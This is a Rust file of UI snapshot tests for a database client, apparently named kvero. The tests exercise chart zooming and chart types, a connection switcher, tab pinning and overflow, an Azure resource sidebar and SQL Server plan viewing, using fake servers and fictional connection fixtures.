        // A drag from 08:00 to 16:00, the band showing; zoomed in, one series alone (Home, Down
        // twice, Alt+S), the values on a log scale; the menu of a right click on web-3's legend
        // row, hidden meanwhile.
        let p = r.tab().current_result().unwrap().chart.widget().plot();
        let y = (p.y + p.h / 2) as f64;
        let at = |h: f64| p.x as f64 + p.w as f64 * h / 23.0;
        r.send(Input::PointerMove { x: at(8.0), y });
        r.send(Input::Press { x: at(8.0), y, button: MouseButton::Left, clicks: 1, mods: NONE });
        r.send(Input::PointerMove { x: at(16.0), y });
        s(&mut r, "04b-zoom-drag");
        r.send(Input::Release { x: at(16.0), y, button: MouseButton::Left });
        r.key(NamedKey::Home, NONE);
        r.key(NamedKey::ArrowDown, NONE);
        r.key(NamedKey::ArrowDown, NONE);
        r.chord("s", M::ALT);
        r.key(NamedKey::F4, M::SHIFT);
        r.menu_pick("Log scale for y");
        r.key(NamedKey::End, NONE);
        s(&mut r, "04c-zoomed-alone-log");
        let row = r.tab().current_result().unwrap().chart.widget().legend_row(2).expect("a legend");
        r.click(row.x + row.w / 2, row.y + row.h / 2, MouseButton::Right);
        s(&mut r, "04d-legend-menu");
        r.key(NamedKey::Escape, NONE);

        // The chart over the grid (Split in the result strip), the grid's cursor on the point
        // picked; the results pane maximized; then the chart alone again.
        let strip = |r: &Rig, hit| r.tab().result_tabs().controls.rect(hit).expect("a control of the strip");
        let press = |r: &mut Rig, b: kvero_ui::canvas::Rect| r.click(b.x + b.w / 2, b.y + b.h / 2, MouseButton::Left);
        let b = strip(&r, StripHit::View(ChartPane::Split));
        press(&mut r, b);
        r.key(NamedKey::ArrowRight, NONE);
        s(&mut r, "04e-split");
        let b = strip(&r, StripHit::Maximize);
        press(&mut r, b);
        s(&mut r, "04f-maximized");
        let b = strip(&r, StripHit::Maximize);
        press(&mut r, b);
        let b = strip(&r, StripHit::View(ChartPane::Alone));
        press(&mut r, b);

        // Sales by region: columns, stacked from the menu (the second stacking).
        r.focus(Focus::Editor);
        r.run_to_end("SELECT region, q1, q2, q3, q4 FROM sales;");
        r.focus(Focus::Results);
        r.key(NamedKey::F4, M::SHIFT);
        r.menu_pick("Column chart");
        r.key(NamedKey::F4, M::SHIFT);
        r.menu_pick("Stacked");
        s(&mut r, "05-stacked-columns");
        // The kind pill's menu: what fits, and what does not and why.
        let b = r.tab().result_tabs().controls.rect(StripHit::Kind).expect("the kind pill");
        r.click(b.x + b.w / 2, b.y + b.h / 2, MouseButton::Left);
        s(&mut r, "05b-kind-menu");
        r.key(NamedKey::Escape, NONE);
        // A pie of the first quarter.
        r.key(NamedKey::F4, M::SHIFT);
        r.menu_pick("Pie chart");
        s(&mut r, "06-pie");
        // A time chart asked of a result without times says what is missing.
        r.set_render(Some(kvero_core::result::chart::Render { visualization: "timechart".into(), ..Default::default() }));
        s(&mut r, "07-no-time");
        // A filter that lets no row through.
        r.set_render(None);
        r.key(NamedKey::F4, M::SHIFT);
        r.menu_pick("Column chart");
        r.type_text("zzz");
        s(&mut r, "07b-no-row");
        r.key(NamedKey::Escape, NONE);

        // A paused result: the chart waits for every row.
        r.key(NamedKey::Escape, NONE);
        r.focus(Focus::Editor);
        r.editor_mut(0).set_text("WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM c WHERE x < 3000) SELECT x, x % 97 AS y FROM c");
        r.key(NamedKey::Enter, M::CONTROL | M::SHIFT);
        r.pump_until("the first page", |a| a.tabs()[0].session_state() == TabState::Paused);
        r.key(NamedKey::F4, NONE);
        r.key(NamedKey::Escape, NONE);
        s(&mut r, "08-paused");
        r.focus(Focus::Results);
        r.key(NamedKey::Enter, NONE);
        r.confirm_with("Load the rest");
        r.pump_until("all rows", |a| a.tabs()[0].results()[0].set.state() == ResultState::Complete);
        r.wait_run();
        s(&mut r, "09-line");

        // The next run, which takes a while and has no result: the chart before stays, washed
        // out under its band.
        r.focus(Focus::Editor);
        r.editor_mut(0)
            .set_text("CREATE TEMP TABLE slow AS WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x + 1 FROM c WHERE x < 200000000) SELECT x FROM c");
        r.key(NamedKey::Enter, M::CONTROL | M::SHIFT);
        r.pump_until("the run to start", |a| a.tab().view() == View::Stale);
        s(&mut r, "10-stale");
        r.key(NamedKey::Escape, NONE);
        r.wait_run();
        drop(r);
        #[cfg(unix)]
        azure_chart(variant, theme, scale);
    }
}

/// Azure Monitor Logs, against a fake server: a time chart zoomed in, the strip offering to run
/// the query for the range zoomed into. Unix only, as `azure_logs`'s fake `az` is a shell script.
#[cfg(unix)]
fn azure_chart(variant: &str, theme: Theme, scale: f32) {
    use super::azure_logs::{WS, fake_az, recorded};
    use kvero_testkit::FakeHttps;

    let fake = FakeHttps::start(|req| recorded(if req.method == "GET" { "meta-la-cut.json" } else { "render-la.json" }));
    let az_dir = tempfile::tempdir().unwrap();
    let logs = format!(
        "[[connection]]\nid = \"logs\"\nname = \"Shop telemetry\"\nengine = \"azure-logs\"\nworkspace = \"{WS}\"\nendpoint = \"{}\"\ntls_ca = \"{}\"\ntimespan = \"P1D\"\n",
        fake.url(),
        fake.ca_file().display()
    );
    let settings = Settings { azure_cli: Some(fake_az(az_dir.path())), ..Settings::default() };
    let Some(mut r) = Rig::builder().connections(&logs).settings(settings).theme(theme, scale).start() else { return };
    r.focus(Focus::Editor);
    r.run_to_end("range t from datetime(2026-01-01) to datetime(2026-01-02) step 6h | render timechart");
    r.focus(Focus::Results);
    let p = r.tab().current_result().unwrap().chart.widget().plot();
    let y = (p.y + p.h / 2) as f64;
    let (a, b) = ((p.x + p.w / 4) as f64, (p.x + 3 * p.w / 4) as f64);
    r.send(Input::PointerMove { x: a, y });
    r.send(Input::Press { x: a, y, button: MouseButton::Left, clicks: 1, mods: NONE });
    r.send(Input::PointerMove { x: b, y });
    r.send(Input::Release { x: b, y, button: MouseButton::Left });
    r.snap(&format!("chart-11-azure-zoomed-{variant}"));
}

/// Connections of the kinds a switcher lists side by side: production and test of the same
/// systems, a SQLite file without an environment, Azure Monitor Logs, a named port and a long
/// host name.
const SWITCHER_CONNS: &str = "\
[[connection]]\nid = \"billing\"\nname = \"Billing PROD\"\ngroup = \"PROD\"\nenv = \"prod\"\nengine = \"mysql\"\nhost = \"10.40.0.12\"\ndatabase = \"billing_v4\"\n\n\
[[connection]]\nid = \"web\"\nname = \"Webshop PROD\"\ngroup = \"PROD\"\nenv = \"prod\"\nengine = \"mssql\"\nhost = \"10.41.0.7\"\ndatabase = \"ShopWebPortal\"\n\n\
[[connection]]\nid = \"geo\"\nname = \"geodata\"\nengine = \"sqlite\"\ndatabase = \"$DIR/geodata.sqlite\"\n\n\
[[connection]]\nid = \"store\"\nname = \"Storefront PROD\"\ngroup = \"PROD\"\nenv = \"prod\"\nengine = \"mysql\"\nhost = \"10.40.0.31\"\ndatabase = \"storefront\"\n\n\
[[connection]]\nid = \"ops\"\nname = \"ops-telemetry\"\nenv = \"dev\"\nengine = \"azure-logs\"\napp_id = \"5c1e8a2d-7b40-4c9e-9f13-2a6d0e4b8c71\"\n\n\
[[connection]]\nid = \"ledger\"\nname = \"Ledger\"\ngroup = \"PROD\"\nenv = \"prod\"\nengine = \"mssql\"\nhost = \"192.168.10.205\"\ndatabase = \"ledger\"\n\n\
[[connection]]\nid = \"book-test\"\nname = \"Bookings TEST\"\ngroup = \"TEST\"\nenv = \"staging\"\nengine = \"mssql\"\nhost = \"192.168.20.4\"\ndatabase = \"bookings\"\n\n\
[[connection]]\nid = \"erp\"\nname = \"ERP\"\ngroup = \"PROD\"\nenv = \"prod\"\nengine = \"mssql\"\nhost = \"192.168.10.36\"\nport = 50000\ndatabase = \"ERP-PROD-2024\"\n\n\
[[connection]]\nid = \"book\"\nname = \"Bookings PROD\"\ngroup = \"PROD\"\nenv = \"prod\"\nengine = \"mssql\"\nhost = \"q7xk2m4pz.database.windows.net\"\ndatabase = \"bookings\"\n\n\
[[connection]]\nid = \"store-test\"\nname = \"Storefront TEST\"\ngroup = \"TEST\"\nenv = \"staging\"\nengine = \"mysql\"\nhost = \"10.40.0.19\"\ndatabase = \"storefront\"\n\n\
[[connection]]\nid = \"crm\"\nname = \"crm-reporting\"\nenv = \"dev\"\nengine = \"postgres\"\nhost = \"localhost\"\nport = 5433\ndatabase = \"crm\"\n";

/// The connection switcher over a list of the kinds above: all of it, then filtered.
#[test]
#[ignore = "writes snapshot images to look at; see the file header"]
fn switcher_snapshots() {
    for (variant, theme, scale) in variants() {
        let Some(mut r) = Rig::builder().connections(SWITCHER_CONNS).theme(theme.clone(), scale).scripted() else { return };
        let s = |r: &mut Rig, name: &str| r.snap(&format!("switcher-{name}-{variant}"));
        r.chord("p", M::CONTROL);
        s(&mut r, "01-all");
        r.type_text("book");
        s(&mut r, "02-filtered");
        r.key(NamedKey::Escape, NONE);
    }
}

/// The tab strip with two pinned tabs, news of a run that ended and of one that failed while
/// another tab showed, a tab's tooltip, and the tab finder.
#[test]
#[ignore = "writes snapshot images to look at; see the file header"]
fn tab_snapshots() {
    for (variant, theme, scale) in variants() {
        let Some(mut r) = Rig::builder().connections(SWITCHER_CONNS).theme(theme.clone(), scale).scripted() else { return };
        let s = |r: &mut Rig, name: &str| r.snap(&format!("tabs-{name}-{variant}"));
        let tabs = [
            ("Billing PROD", "SELECT * FROM invoices"),
            ("Webshop PROD", "SELECT * FROM orders"),
            ("Bookings TEST", "SELECT * FROM shipments"),
            ("geodata", "SELECT * FROM stock"),
            ("crm-reporting", "SELECT * FROM visits"),
        ];
        for (i, (conn, sql)) in tabs.iter().enumerate() {
            if i > 0 {
                r.chord("t", M::CONTROL);
            }
            r.switch_to(conn);
            r.set_sql(sql);
        }
        for i in [1, 2] {
            r.chord(&i.to_string(), M::CONTROL);
            let t = r.strip_tab(i - 1);
            r.click(t.x + t.w / 2, t.y + t.h / 2, MouseButton::Right);
            r.menu_pick("Pin tab");
        }
        // Shipments and stock run, and end while visits shows: one well, one failing.
        let ids: Vec<_> = r.tabs().iter().map(|t| t.id()).collect();
        for i in [3, 4] {
            r.chord(&i.to_string(), M::CONTROL);
            r.key(NamedKey::Enter, M::CONTROL);
        }
        let (ok, failing) = (r.start(ids[2]), r.start(ids[3]));
        r.chord("5", M::CONTROL);
        ok.select(&mut r, "n", &[1, 2, 3]);
        ok.done(&mut r);
        failing.failed(&mut r, DbError::new(Stage::Query, "no such table: stock"));
        s(&mut r, "01-strip");
        let t = r.strip_tab(3);
        r.rest_on(t.x + t.w / 2, t.y + t.h / 2);
        s(&mut r, "02-tooltip");
        r.chord("O", M::CONTROL | M::SHIFT);
        s(&mut r, "03-finder");
        r.type_text("prod");
        s(&mut r, "04-finder-filtered");
        r.key(NamedKey::Escape, NONE);
        // A pinned tab's menu, the shown tab's from the keyboard, the strip's past the tabs.
        let t = r.strip_tab(0);
        r.click(t.x + t.w / 2, t.y + t.h / 2, MouseButton::Right);
        s(&mut r, "05-pinned-menu");
        r.key(NamedKey::Escape, NONE);
        r.key(NamedKey::F10, M::SHIFT);
        r.menu_pick("This tab ▸");
        s(&mut r, "06-menu-from-keys");
        r.key(NamedKey::Escape, NONE);
        let (x, y) = (r.layout().tabs.right() - 40, t.y + t.h / 2);
        r.click(x, y, MouseButton::Right);
        s(&mut r, "07-strip-menu");
        r.key(NamedKey::Escape, NONE);
        // Close others on the shown tab, then the menu offers them all back, and they come.
        let t = r.strip_tab(4);
        r.click(t.x + t.w / 2, t.y + t.h / 2, MouseButton::Right);
        r.menu_pick("Close others");
        if !r.no_modal() {
            s(&mut r, "08-close-others-question");
            r.key(NamedKey::Enter, NONE);
        }
        r.click(x, y, MouseButton::Right);
        s(&mut r, "09-reopen-several");
        r.key(NamedKey::Escape, NONE);
        r.chord("T", M::CONTROL | M::SHIFT);
        s(&mut r, "10-reopened");
    }
}

/// The strip in a narrow window: two pinned tabs, and news on tabs hidden behind "+N".
#[test]
#[ignore = "writes snapshot images to look at; see the file header"]
fn tab_overflow_snapshots() {
    for (variant, theme, scale) in variants() {
        let Some(mut r) = Rig::builder().connections(SWITCHER_CONNS).theme(theme.clone(), scale).window(820, 600).scripted() else { return };
        let s = |r: &mut Rig, name: &str| r.snap(&format!("tabs-narrow-{name}-{variant}"));
        let tabs = ["invoices", "orders", "shipments", "stock", "visits", "payments", "returns"];
        for (i, table) in tabs.iter().enumerate() {
            if i > 0 {
                r.chord("t", M::CONTROL);
            }
            r.switch_to(if i < 2 { "Billing PROD" } else { "geodata" });
            r.set_sql(&format!("SELECT * FROM {table}"));
        }
        for i in [1, 2] {
            r.chord(&i.to_string(), M::CONTROL);
            r.key(NamedKey::F10, M::SHIFT);
            r.menu_pick("This tab ▸");
            r.menu_pick("Pin tab");
        }
        let ids: Vec<_> = r.tabs().iter().map(|t| t.id()).collect();
        r.chord("3", M::CONTROL);
        r.key(NamedKey::Enter, M::CONTROL);
        let run = r.start(ids[2]);
        r.chord("9", M::CONTROL);
        run.failed(&mut r, DbError::new(Stage::Query, "no such table: shipments"));
        s(&mut r, "01-strip");
        r.chord("1", M::CONTROL);
        s(&mut r, "02-pinned-shown");
        // The "+N" just left of the "+", its menu naming the failure.
        let strip = r.layout().tabs;
        r.click(strip.right() - (48.0 * scale) as i32, strip.y + strip.h / 2, MouseButton::Left);
        s(&mut r, "03-more-menu");
        r.key(NamedKey::Escape, NONE);
        // Five pinned, narrower; then seven, more than leave room for the others: the strip
        // scrolls over them all.
        for i in [3, 4, 5] {
            r.chord(&i.to_string(), M::CONTROL);
            r.key(NamedKey::F10, M::SHIFT);
            r.menu_pick("This tab ▸");
            r.menu_pick("Pin tab");
        }
        r.chord("9", M::CONTROL);
        s(&mut r, "04-five-pinned");
        for i in [6, 7] {
            r.chord(&i.to_string(), M::CONTROL);
            r.key(NamedKey::F10, M::SHIFT);
            r.menu_pick("This tab ▸");
            r.menu_pick("Pin tab");
        }
        r.chord("9", M::CONTROL);
        s(&mut r, "05-pinned-overflow");
    }
}

/// The Azure view with names as organizations give them, which do not fit the sidebar: told
/// apart, whole in the tooltip, a tree longer than the sidebar between the headers that stay,
/// what the filter found and that it found nothing, a sign-in that ended, and the menus.
fn azure_long_names(variant: &str, theme: Theme, scale: f32) {
    use super::azure_view::*;
    use kvero::sidebar::{AzKind, AzNode};
    use kvero_core::config::azure::{AzAccounts, Query};
    let s = |r: &mut Rig, name: &str| r.snap(&format!("azure-{name}-{variant}"));
    let file = format!("{SET_UP}\n[azure.global.subscription.{SUB}]\nmcp = \"run\"\nenv = \"prod\"\n");
    let Some(mut r) = Rig::builder().connections(&file).theme(theme, scale).scripted() else { return };
    r.fix_wall_clock(SystemTime::now());
    r.chord("m", M::CONTROL | M::SHIFT);
    let list = listing(&r);
    let mut accounts = AzAccounts { subscriptions: vec![subscription(SUB, "Contoso Platform Production", TENANT)], tenants: Vec::new() };
    accounts.subscriptions[0].account.name = "ann@contoso.com".into();
    r.event(Event::AzureListed { list, result: Ok(accounts.clone()) });
    let server_name = "sql-contoso-platform-prod-weu-001";
    let apps: Vec<_> = ["billing", "orders", "shipping"]
        .iter()
        .enumerate()
        .map(|(i, n)| app(SUB, &format!("appi-contoso-platform-{n}-prod-weu"), &format!("9f4a0000-0000-4000-8000-00000000000{i}")))
        .collect();
    let mut sql = vec![server(SUB, server_name), server(SUB, "sql-contoso-platform-prod-weu-002")];
    sql.push(database(SUB, "sql-contoso-platform-prod-weu-002", "archive"));
    for n in ["billing", "catalog", "customers", "identity", "invoices", "orders", "payments", "pricing", "reporting", "shipping", "stock", "support"] {
        for env in ["prod", "stage"] {
            sql.push(database(SUB, server_name, &format!("sqldb-contoso-platform-{n}-{env}")));
        }
    }
    r.event(Event::AzurePartListed { list, part: Box::new(answered(TENANT, Query::Monitor, SUB, apps)) });
    r.event(Event::AzurePartListed { list, part: Box::new(answered(TENANT, Query::Sql, SUB, sql)) });
    r.event(Event::AzureListDone { list });
    let host = AzNode::Server(SUB.into(), format!("{server_name}.database.windows.net"));
    for n in [AzNode::Subscription(SUB.into()), AzNode::Kind(SUB.into(), AzKind::Apps), AzNode::Kind(SUB.into(), AzKind::SqlServers), host] {
        open(&mut r, &n);
    }
    r.focus(Focus::Sidebar);
    let first = AzNode::Resource(db_id(&r, &format!("{server_name}/sqldb-contoso-platform-billing-prod")));
    let rect = r.sidebar().row_rect(&node(&r, &first).unwrap()).unwrap();
    r.rest_on(rect.x + 60, rect.y + rect.h / 2);
    s(&mut r, "12-long-names");
    r.send(Input::WheelLines { x: 0.0, y: -5.0, mods: NONE });
    r.pass(Duration::from_millis(1000));
    r.wake(r.now());
    s(&mut r, "13-long-tree-scrolled");
    r.type_text("invoices");
    s(&mut r, "14-filter-long-names");
    let row = node(&r, &AzNode::Resource(db_id(&r, &format!("{server_name}/sqldb-contoso-platform-invoices-prod")))).unwrap();
    let rect = r.sidebar().row_rect(&row).unwrap();
    r.click(rect.x + 60, rect.y + rect.h / 2, MouseButton::Right);
    s(&mut r, "15-row-menu");
    r.menu_pick("MCP ▸");
    s(&mut r, "16-second-menu");
    r.key(NamedKey::Escape, NONE);
    r.key(NamedKey::Escape, NONE);
    r.type_text("zzz");
    s(&mut r, "17-no-match");
    r.key(NamedKey::Escape, NONE);
    refresh(&mut r);
    let list = listing(&r);
    r.event(Event::AzureListed { list, result: Ok(accounts) });
    let mut failed = answered(TENANT, Query::Sql, SUB, vec![]);
    failed.named.clear();
    failed.error = Some(format!("the Azure CLI could not get a token (AADSTS700082, tenant {TENANT}): run `az login --tenant {TENANT}`, then try again"));
    r.event(Event::AzurePartListed { list, part: Box::new(failed) });
    r.key(NamedKey::Home, NONE);
    r.pass(Duration::from_millis(1000));
    r.wake(r.now());
    r.draw();
    let rect = r.sidebar().row_rect(&node(&r, &AzNode::Subscription(SUB.into())).unwrap()).unwrap();
    r.rest_on(rect.x + 60, rect.y + rect.h / 2);
    s(&mut r, "18-sign-in-ended-while-listing");
}

/// The Azure view: before it is set up, while its first listing runs, not signed in, a listed
/// tree of two tenants with a server open, the filter, a failed part beside a gone resource,
/// the marks of SQL rows with a mark's tooltip, and the tree by resource group with workspaces
/// and the header's menu.
#[test]
#[ignore = "writes snapshot images to look at; see the file header"]
fn azure_view_snapshots() {
    use super::azure_view::*;
    use kvero::sidebar::{AzKind, AzNode};
    use kvero_core::config::azure::{AzAccounts, Query};
    for (variant, theme, scale) in variants() {
        let s = |r: &mut Rig, name: &str| r.snap(&format!("azure-{name}-{variant}"));
        let Some(mut r) = Rig::builder().theme(theme.clone(), scale).scripted() else { return };
        r.chord("m", M::CONTROL | M::SHIFT);
        s(&mut r, "01-not-set-up");

        let Some(mut r) = Rig::builder().connections(SET_UP).theme(theme.clone(), scale).scripted() else { return };
        r.chord("m", M::CONTROL | M::SHIFT);
        s(&mut r, "02-listing");
        let list = listing(&r);
        r.event(Event::AzureListed { list, result: Ok(AzAccounts::default()) });
        r.event(Event::AzureListDone { list });
        s(&mut r, "03-not-signed-in");

        let Some(mut r) = Rig::builder().connections(SET_UP).theme(theme.clone(), scale).scripted() else { return };
        r.fix_wall_clock(SystemTime::now());
        r.chord("m", M::CONTROL | M::SHIFT);
        two_tenants(&mut r);
        s(&mut r, "04-tenants");
        for n in [
            AzNode::Tenant(TENANT.into()),
            AzNode::Subscription(SUB.into()),
            AzNode::Kind(SUB.into(), AzKind::Apps),
            AzNode::Kind(SUB.into(), AzKind::SqlServers),
            AzNode::Server(SUB.into(), "shop-sql.database.windows.net".into()),
        ] {
            open(&mut r, &n);
        }
        r.switch_to("shop-sql/orders");
        r.focus(Focus::Sidebar);
        s(&mut r, "05-tree");
        r.type_text("bill");
        s(&mut r, "06-filter");
        r.key(NamedKey::Escape, NONE);

        refresh(&mut r);
        let list = listing(&r);
        let accounts =
            AzAccounts { subscriptions: vec![subscription(SUB, "Contoso Prod", TENANT), subscription(SUB2, "Fabrikam Dev", T2)], tenants: Vec::new() };
        r.event(Event::AzureListed { list, result: Ok(accounts) });
        r.event(Event::AzurePartListed { list, part: Box::new(answered(TENANT, Query::Monitor, SUB, vec![])) });
        let mut failed = answered(TENANT, Query::Sql, SUB, vec![]);
        failed.named.clear();
        failed.error = Some("Azure Resource Graph refused (403 AuthorizationFailed). Azure said: No.".into());
        r.event(Event::AzurePartListed { list, part: Box::new(failed) });
        r.event(Event::AzureListDone { list });
        s(&mut r, "07-failed-and-gone");

        let file = format!("{SET_UP}\n[azure.global.tenant.{TENANT}]\nhide = true\n\n[azure.global.tenant.{T2}]\nhide = true\n");
        let Some(mut r) = Rig::builder().connections(&file).theme(theme.clone(), scale).scripted() else { return };
        r.chord("m", M::CONTROL | M::SHIFT);
        two_tenants(&mut r);
        s(&mut r, "11-all-hidden");

        let Some(mut r) = Rig::builder().connections(SET_UP).theme(theme.clone(), scale).scripted() else { return };
        r.fix_wall_clock(SystemTime::now());
        r.chord("m", M::CONTROL | M::SHIFT);
        sql_tree(&mut r);
        let row = node(&r, &AzNode::Server(SUB.into(), "shop-sql.database.windows.net".into())).unwrap();
        let rect = r.sidebar().row_rect(&row).unwrap();
        r.send(Input::PointerMove { x: f64::from(rect.x + 60), y: f64::from(rect.y + rect.h / 2) });
        if let Some(due) = r.wake_deadline() {
            r.pass(Duration::from_millis(600));
            r.wake(due.max(r.now()));
        }
        s(&mut r, "08-sql-marks");

        let Some(mut r) = Rig::builder().connections(SET_UP).theme(theme.clone(), scale).scripted() else { return };
        r.chord("m", M::CONTROL | M::SHIFT);
        let list = listing(&r);
        r.event(Event::AzureListed { list, result: Ok(super::azure_view::accounts()) });
        let ws = workspace(SUB, "shop-logs", "8e3f0000-0000-4000-8000-000000000000");
        let mut ai = app(SUB, "shop-ai", APP);
        ai.workspace = Some(ws.arm_id.clone());
        let mut crm = app(SUB, "crm-ai", "9f4a0000-0000-4000-8000-000000000000");
        crm.resource_group = "crm".into();
        r.event(Event::AzurePartListed { list, part: Box::new(answered(TENANT, Query::Monitor, SUB, vec![ai, ws, crm])) });
        r.event(Event::AzurePartListed {
            list,
            part: Box::new(answered(TENANT, Query::Sql, SUB, vec![server(SUB, "shop-sql"), database(SUB, "shop-sql", "orders")])),
        });
        r.event(Event::AzureListDone { list });
        let header = r.sidebar().row_rect(&Row::Section(kvero::sidebar::Section::Azure)).unwrap();
        r.click(header.x + 30, header.y + header.h / 2, MouseButton::Right);
        r.menu_pick("Log Analytics workspaces");
        r.click(header.x + 30, header.y + header.h / 2, MouseButton::Right);
        r.menu_pick("Group by resource group");
        for n in
            [AzNode::Subscription(SUB.into()), AzNode::Group(SUB.into(), "shop".into()), AzNode::Server(SUB.into(), "shop-sql.database.windows.net".into())]
        {
            open(&mut r, &n);
        }
        s(&mut r, "09-by-group");
        r.click(header.x + 30, header.y + header.h / 2, MouseButton::Right);
        s(&mut r, "10-header-menu");
        azure_long_names(variant, theme, scale);
    }
}

/// The cell viewer with SQL Server's plans: a seek with a key lookup as its steps, a plan that
/// ran with a sort that spilled, and the first one's XML after the switch.
#[test]
#[ignore = "writes snapshot images to look at; see the file header"]
fn plan_snapshots() {
    let quoted = |xml: &str| xml.replace('\'', "''");
    let sql = format!(
        "SELECT 1 AS plan_id, '{}' AS query_plan UNION ALL SELECT 2, '{}';",
        quoted(include_str!("../../../core/src/showplan/fixtures/seek_and_lookup.xml")),
        quoted(include_str!("../../../core/src/showplan/fixtures/actual_sort_spill.xml")),
    );
    for (variant, theme, scale) in variants() {
        let conns = sqlite_conn("k", "Plans", "k.sqlite", "");
        let Some(mut r) = Rig::builder().connections(&conns).theme(theme.clone(), scale).start() else { return };
        sqlite_file(r.dir.path(), "k.sqlite");
        let s = |r: &mut Rig, name: &str| r.snap(&format!("plan-{name}-{variant}"));
        r.run_to_end(&sql);
        r.focus(Focus::Results);
        r.key(NamedKey::F3, NONE);
        r.key(NamedKey::ArrowRight, NONE);
        s(&mut r, "01-steps");
        r.key(NamedKey::ArrowDown, NONE);
        s(&mut r, "02-actual");
        r.key(NamedKey::ArrowUp, NONE);
        let switch = r.viewer().switch_button();
        r.click(switch.x + switch.w / 2, switch.y + switch.h / 2, MouseButton::Left);
        s(&mut r, "03-xml");
    }
}
